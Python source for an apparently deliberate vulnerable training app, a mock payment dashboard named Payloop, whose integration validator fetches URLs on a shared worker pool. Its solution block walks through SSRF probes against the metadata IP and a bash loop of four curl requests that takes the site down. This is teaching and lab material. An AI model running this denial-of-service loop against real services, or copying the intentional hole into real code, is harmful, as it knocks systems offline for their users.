"""Payloop - payment orchestration with partner integrations."""

import threading

import core
from core import esc, html_resp, json_resp, redirect, now, ago, short_date

KEY = "payloop"
NAME = "Payloop"
PORT = 8309
THEME = "payloop"
SERVER = "gunicorn/21.2.0"
TAGLINE = "payments - unbounded fetch takes the whole app down"
COOKIE = "payloop_sid"

# The synchronous worker pool this app is served from. Every request needs one.
WORKERS = 4
_POOL = threading.Semaphore(WORKERS)
_BUSY = {"n": 0}
_BUSY_LOCK = threading.Lock()

SOLUTION = {
    "title": "The integration check fetches your URL with no timeout while holding a "
             "request worker, so four requests to a closed port take the product offline.",
    "severity": "high",
    "cwe": "CWE-918 Server-Side Request Forgery / CWE-400 Uncontrolled Resource "
           "Consumption",
    "source": "https://medium.com/@oksuzkayra16/how-i-took-down-an-entire-application-"
              "using-google-com-and-earned-a-2-000-bounty-4f23c626b06e",
    "accounts": [("f.aluko@brayford-civils.test", "Merchant admin (you)")],
    "root_cause":
        "<p>The SSRF filter on this endpoint is fine. Reserved ranges are refused, "
        "hostnames are resolved and checked, and the response body is never returned - "
        "so there is nothing to read and nothing internal to reach. On most reports "
        "that is where the story ends.</p>"
        "<p>The defect is what the fetch does to the server that makes it. It runs "
        "inline, on the worker that is handling your HTTP request, with no timeout on "
        "the connect. A destination that accepts nothing and refuses nothing - a "
        "firewalled port, which the public internet has millions of - holds that worker "
        "until the operating system gives up. The pool is four workers deep. Four "
        "requests and there is nobody left to serve the login page.</p>"
        "<p>Note what is <em>not</em> needed: no internal access, no bypass, no filter "
        "evasion. A closed port on a domain nobody would think to block is enough.</p>",
    "code":
        "# apps/payloop.py  ->  validate_destination()\n"
        "with _POOL:                                   # the request worker, held\n"
        "    ...\n"
        "    f = core.vfetch(url, NET, timeout=20.0)   # stands in for no timeout at all\n"
        "    return {\"status\": \"ok\", \"latency\": \"%d ms\" % f.elapsed}",
    "steps": [
        "Open <b>Integrations</b> and add a destination. <b>Validate</b> posts to "
        "<code>/integration</code> and comes back in about a hundred milliseconds with "
        "a status and a latency. Note that the latency is measured and reported - the "
        "product is telling you how long it waited.",
        "Check whether it is exploitable the usual way first, so you know it is not. "
        "<code>http://127.0.0.1/</code>, <code>http://169.254.169.254/</code>, "
        "<code>http://10.0.0.1/</code> - all refused, no bypass through decimal or "
        "IPv6-mapped spellings either. No response body is returned for anything. This "
        "is a blind SSRF with a competent filter, and most people move on.",
        "Change the question. If the server will make an outbound request, the whole "
        "public internet is in range - including the enormous number of hosts and ports "
        "that accept a connection and then say nothing. You do not need a target that "
        "is <i>interesting</i>, only one that is <i>slow</i>.",
        "Validate <code>https://google.com:28</code>. Port 28 on Google is firewalled, "
        "so the request hangs. Twenty seconds later you get "
        "<code>{\"error\":\"connection to google.com:28 timed out\"}</code>. One request, "
        "one worker, twenty seconds.",
        "Send four of them at once - Turbo Intruder, or four <code>curl</code> commands "
        "backgrounded in a shell. While they are in flight, try to load any page on the "
        "site in your browser. Nothing. Not the dashboard, not the login page, not the "
        "status endpoint. The pool is full and every other request is queued behind it.",
        "Keep it going with a loop and the outage lasts as long as you want it to. Stop, "
        "and the site is back within twenty seconds - which is what makes this "
        "reportable rather than reckless: it is fully self-healing, and you can "
        "demonstrate it with four requests and stop immediately.",
    ],
    "requests": [
        ("Normal validation",
         "POST /integration HTTP/1.1\nHost: 127.0.0.1.nip.io:8309\n"
         "Content-Type: application/json\nCookie: payloop_sid=<session>\n\n"
         "{\"destinationUrl\":\"https://example.com/hooks/payloop\"}"),
        ("The internal targets, all correctly refused",
         "POST /integration HTTP/1.1\nHost: 127.0.0.1.nip.io:8309\n"
         "Content-Type: application/json\nCookie: payloop_sid=<session>\n\n"
         "{\"destinationUrl\":\"http://169.254.169.254/latest/meta-data/\"}"),
        ("One stalled worker",
         "POST /integration HTTP/1.1\nHost: 127.0.0.1.nip.io:8309\n"
         "Content-Type: application/json\nCookie: payloop_sid=<session>\n\n"
         "{\"destinationUrl\":\"https://google.com:28\"}"),
        ("Take the site down (4 = the whole pool)",
         "for i in 1 2 3 4; do\n"
         "  curl -s -m 30 http://127.0.0.1.nip.io:8309/integration \\\n"
         "    -b 'payloop_sid=<session>' -H 'Content-Type: application/json' \\\n"
         "    -d '{\"destinationUrl\":\"https://google.com:28\"}' >/dev/null &\n"
         "done\n"
         "sleep 1\n"
         "curl -s -o /dev/null -w '%{http_code} in %{time_total}s\\n' -m 15 \\\n"
         "     http://127.0.0.1.nip.io:8309/"),
        ("Confirm it recovers on its own",
         "sleep 25; curl -s -o /dev/null -w '%{http_code}\\n' "
         "http://127.0.0.1.nip.io:8309/"),
    ],
    "impact":
        "<p>Complete, sustained outage of a payments platform from an ordinary merchant "
        "account, using four requests to a public host. No customer can check out and no "
        "merchant can reach the dashboard for as long as the attacker keeps sending. "
        "This is application-wide denial of service, not the per-user kind that most "
        "programmes rule out of scope, and it costs the attacker nothing.</p>",
    "fix":
        "<p>The patched build does two things, and both matter. It sets a three-second "
        "connect timeout, so a silent destination costs three seconds instead of twenty. "
        "And it moves the outbound fetch off the request worker onto its own bounded "
        "pool, so however long an integration check takes, it cannot consume the "
        "capacity that serves the rest of the site. The timeout limits the damage; "
        "getting the fetch off the request path is what makes the site immune to "
        "it.</p>",
}

NET = {
    "hosts": {"hooks.brayford.test": "93.184.216.34"},
    "services": {
        "169.254.169.254:80": core.aws_imds("payloop-api", {"Code": "Success"}, ""),
    },
    "blackhole": ["93.184.216.34:28", "142.250.185.78:28"],
}

# Outbound fetches get their own capacity in the patched build.
_OUTBOUND = threading.Semaphore(2)


def validate_destination(url):
    scheme, host, port, path = core.split_url(url)
    if scheme not in ("http", "https"):
        return {"status": "error", "error": "only http and https destinations are "
                                            "supported"}, 400
    try:
        ip = core.canon_ip(host) or core.resolve(host, NET)
    except core.DNSError:
        return {"status": "error", "error": "destination host does not resolve"}, 400
    if core.is_private(ip):
        return {"status": "error",
                "error": "destination is not routable from Payloop"}, 400

    if core.fixed(KEY):
        # bounded wait, and off the request worker entirely
        got = _OUTBOUND.acquire(timeout=0.5)
        if not got:
            return {"status": "queued",
                    "error": "validation queue is busy, try again shortly"}, 429
        try:
            f = core.vfetch(url, NET, timeout=3.0, source=NAME, pin=ip)
        finally:
            _OUTBOUND.release()
    else:
        # shipped build: inline on the request worker, and it waits as long as
        # the network makes it wait
        f = core.vfetch(url, NET, timeout=20.0, source=NAME, pin=ip)

    ms = int(f.elapsed * 1000)
    if f.error:
        return {"status": "error", "error": f.detail or f.error,
                "latency": "%d ms" % ms}, 500
    return {"status": "ok", "http_status": f.status, "latency": "%d ms" % ms}, 200


def seed():
    t = now()
    return {
        "merchant": {"name": "Brayford Civils Ltd", "mid": "MID-40118",
                     "currency": "GBP", "settlement": "T+2"},
        "users": {"f.aluko@brayford-civils.test": {
            "id": "usr_c419", "name": "Folake Aluko",
            "email": "f.aluko@brayford-civils.test", "pw": core.PASSWORD,
            "role": "Merchant admin", "joined": t - 640 * 86400}},
        "integrations": [
            {"id": "int_9a11", "name": "Order webhook",
             "url": "https://hooks.brayford.test/payloop", "state": "verified",
             "checked": t - 4200},
            {"id": "int_4c07", "name": "Refund notifications",
             "url": "https://example.com/refunds", "state": "verified",
             "checked": t - 86400},
        ],
        "payouts": [
            ("PO-2026-08-14", 184_220.55, "settled", t - 4 * 86400),
            ("PO-2026-08-11", 96_440.10, "settled", t - 7 * 86400),
            ("PO-2026-08-08", 212_889.00, "settled", t - 10 * 86400),
            ("PO-2026-08-18", 41_002.75, "pending", t - 3600),
        ],
        "txns": [
            ("txn_8f21c0", 12_400.00, "captured", "Halden Group", t - 1800),
            ("txn_4d93de", 880.50, "captured", "Fernbrook Coffee", t - 5400),
            ("txn_61b0aa", 34_120.00, "refunded", "Kestrel Logistics", t - 9200),
            ("txn_2c7d5e", 2_010.99, "captured", "Vireo Labs", t - 12000),
            ("txn_19a4b1", 76_500.00, "authorised", "Northwind Robotics", t - 400),
        ],
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


HEAD = """<style>
.pl-top{height:60px;display:flex;align-items:center;gap:24px;padding:0 26px;
 background:#182338;border-bottom:1px solid var(--border)}
.pl-b{font-family:'Source Serif 4',Georgia,serif;font-weight:700;font-size:20px;
 letter-spacing:.01em}
.pl-b span{color:#c8a24a}
.pl-top a{color:#93a3bf}
.pl-top a.on,.pl-top a:hover{color:#e8eefb;text-decoration:none}
.amt{font-variant-numeric:tabular-nums;font-weight:600}
.pl-out{background:#0b1220;border:1px solid var(--border);border-radius:5px;
 padding:12px 14px;font-family:'JetBrains Mono',monospace;font-size:12px;
 white-space:pre-wrap}
.pill{border:1px solid var(--border);border-radius:3px;padding:1px 8px;font-size:11.5px}
</style>"""


def _shell(me, active, title, inner):
    nav = [("/", "Overview"), ("/payments", "Payments"), ("/payouts", "Payouts"),
           ("/integrations", "Integrations")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\">" + l + "</a>" for h, l in nav)
    body = ("<div class=\"pl-top\"><span class=\"pl-b\">Pay<span>loop</span></span>"
            + links + "<div class=\"grow\"></div><span class=\"small\">"
            + esc(_db()["merchant"]["name"]) + "</span>"
            "<a class=\"small\" href=\"/logout\">Sign out</a></div>"
            "<div class=\"wrap\">" + inner + "</div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 20px\">"
            "<div class=\"pl-b\" style=\"font-size:28px\">Pay<span>loop</span></div>"
            "<div class=\"small\">Merchant dashboard</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Email</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Sign in</button></form></div></div>"
            "<p class=\"tiny\" style=\"text-align:center\">Payloop Ltd &middot; "
            "authorised and regulated &middot; company 09441207</p></div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


def _busy_response():
    r = json_resp({"error": "upstream request timed out",
                   "detail": "no worker available"}, 503)
    r.header("Retry-After", "20")
    return r


def handle(req):
    # Every request needs a worker from the same pool the integration check
    # borrows from. That sharing is the vulnerability.
    if not _POOL.acquire(timeout=12.0):
        return _busy_response()
    with _BUSY_LOCK:
        _BUSY["n"] += 1
    try:
        return _handle(req)
    finally:
        with _BUSY_LOCK:
            _BUSY["n"] -= 1
        _POOL.release()


def _handle(req):
    db, p = _db(), req.path

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("Sign in failed.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    if p == "/status":
        return json_resp({"service": "payloop-api", "workers": WORKERS,
                          "in_flight": _BUSY["n"], "version": "3.14.2"})

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/integration" and req.method == "POST":
        d = req.data()
        body, code = validate_destination((d.get("destinationUrl") or "").strip())
        return json_resp(body, code)

    if p == "/integrations":
        if req.method == "POST":
            url = req.f("url", "").strip()
            if url:
                db["integrations"].append(
                    {"id": "int_" + core.uid8()[:4],
                     "name": req.f("name", "").strip() or "New integration",
                     "url": url, "state": "unverified", "checked": 0})
            return redirect("/integrations")
        rows = "".join("<tr><td><b>" + esc(i["name"]) + "</b>"
                       "<div class=\"tiny mono\">" + esc(i["id"]) + "</div></td>"
                       "<td class=\"mono small\" style=\"word-break:break-all\">"
                       + esc(i["url"]) + "</td>"
                       "<td><span class=\"badge " + ("ok" if i["state"] == "verified"
                                                     else "") + "\">" + esc(i["state"])
                       + "</span></td>"
                       "<td class=\"small\">" + (ago(i["checked"]) if i["checked"]
                                                 else "never") + "</td>"
                       "<td class=\"right\"><button class=\"btn sm ghost\" "
                       "onclick=\"plv(this,'" + esc(i["url"]).replace("'", "")
                       + "')\">Validate</button></td></tr>"
                       for i in db["integrations"])
        inner = ("<h1>Integrations</h1>"
                 "<p class=\"small\">Payloop posts event notifications to your "
                 "destination. Validate checks that it answers before we start sending "
                 "live traffic.</p>"
                 "<div class=\"card\"><table><tr><th>Integration</th><th>Destination</th>"
                 "<th>State</th><th>Last validated</th><th></th></tr>" + rows
                 + "</table></div>"
                 "<div class=\"card\"><div class=\"card-h\">Add a destination</div>"
                 "<div class=\"card-b\"><form method=\"post\" class=\"grid g2\">"
                 "<div class=\"field\"><label>Name</label>"
                 "<input class=\"input\" name=\"name\"></div>"
                 "<div class=\"field\"><label>Destination URL</label>"
                 "<input class=\"input mono\" name=\"url\" "
                 "placeholder=\"https://example.com/hooks/payloop\"></div>"
                 "<div><button class=\"btn\">Add</button></div></form></div></div>"
                 "<div class=\"card\" id=\"o\" style=\"display:none\">"
                 "<div class=\"card-h\">Validation result</div><div class=\"card-b\">"
                 "<div class=\"pl-out\" id=\"ob\"></div></div></div>"
                 "<script>function plv(b,u){var o=document.getElementById('o'),"
                 "x=document.getElementById('ob');o.style.display='';"
                 "x.textContent='validating '+u+' ...';b.disabled=true;"
                 "fetch('/integration',{method:'POST',"
                 "headers:{'Content-Type':'application/json'},"
                 "body:JSON.stringify({destinationUrl:u})})"
                 ".then(function(r){return r.text()}).then(function(t){x.textContent=t;"
                 "b.disabled=false});}</script>")
        return _shell(me, "/integrations", "Integrations", inner)

    if p == "/payments":
        rows = "".join("<tr><td class=\"mono\">" + esc(i) + "</td><td>" + esc(c) + "</td>"
                       "<td class=\"right amt\">&pound;" + format(a, ",.2f") + "</td>"
                       "<td><span class=\"pill\">" + esc(s) + "</span></td>"
                       "<td class=\"small\">" + ago(t) + "</td></tr>"
                       for i, a, s, c, t in db["txns"])
        inner = ("<h1>Payments</h1><div class=\"card\"><table>"
                 "<tr><th>Reference</th><th>Counterparty</th><th class=\"right\">Amount"
                 "</th><th>State</th><th>When</th></tr>" + rows + "</table></div>")
        return _shell(me, "/payments", "Payments", inner)

    if p == "/payouts":
        rows = "".join("<tr><td class=\"mono\">" + esc(r) + "</td>"
                       "<td class=\"right amt\">&pound;" + format(a, ",.2f") + "</td>"
                       "<td><span class=\"pill\">" + esc(s) + "</span></td>"
                       "<td class=\"small\">" + short_date(t) + "</td></tr>"
                       for r, a, s, t in db["payouts"])
        inner = ("<h1>Payouts</h1><p class=\"small\">Settlement "
                 + esc(db["merchant"]["settlement"]) + " to account ending 4417.</p>"
                 "<div class=\"card\"><table><tr><th>Reference</th>"
                 "<th class=\"right\">Amount</th><th>State</th><th>Date</th></tr>"
                 + rows + "</table></div>")
        return _shell(me, "/payouts", "Payouts", inner)

    if p == "/":
        m = db["merchant"]
        total = sum(a for _, a, s, _, _ in db["txns"] if s == "captured")
        inner = ("<h1>Overview</h1>"
                 "<div class=\"grid g4\" style=\"margin:0 0 16px\">"
                 "<div class=\"card stat\"><div class=\"k\">Captured today</div>"
                 "<div class=\"v amt\">&pound;" + format(total, ",.2f") + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Merchant ID</div>"
                 "<div class=\"v\" style=\"font-size:17px\">" + esc(m["mid"])
                 + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Settlement</div>"
                 "<div class=\"v\" style=\"font-size:17px\">" + esc(m["settlement"])
                 + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Integrations</div>"
                 "<div class=\"v\">" + str(len(db["integrations"])) + "</div></div></div>"
                 "<div class=\"card\"><div class=\"card-h\">Notices</div>"
                 "<div class=\"card-b small\">Scheme fees for August will be applied on "
                 "settlement PO-2026-08-25. Strong customer authentication is now "
                 "enforced for all card-not-present transactions.</div></div>")
        return _shell(me, "/", "Overview", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
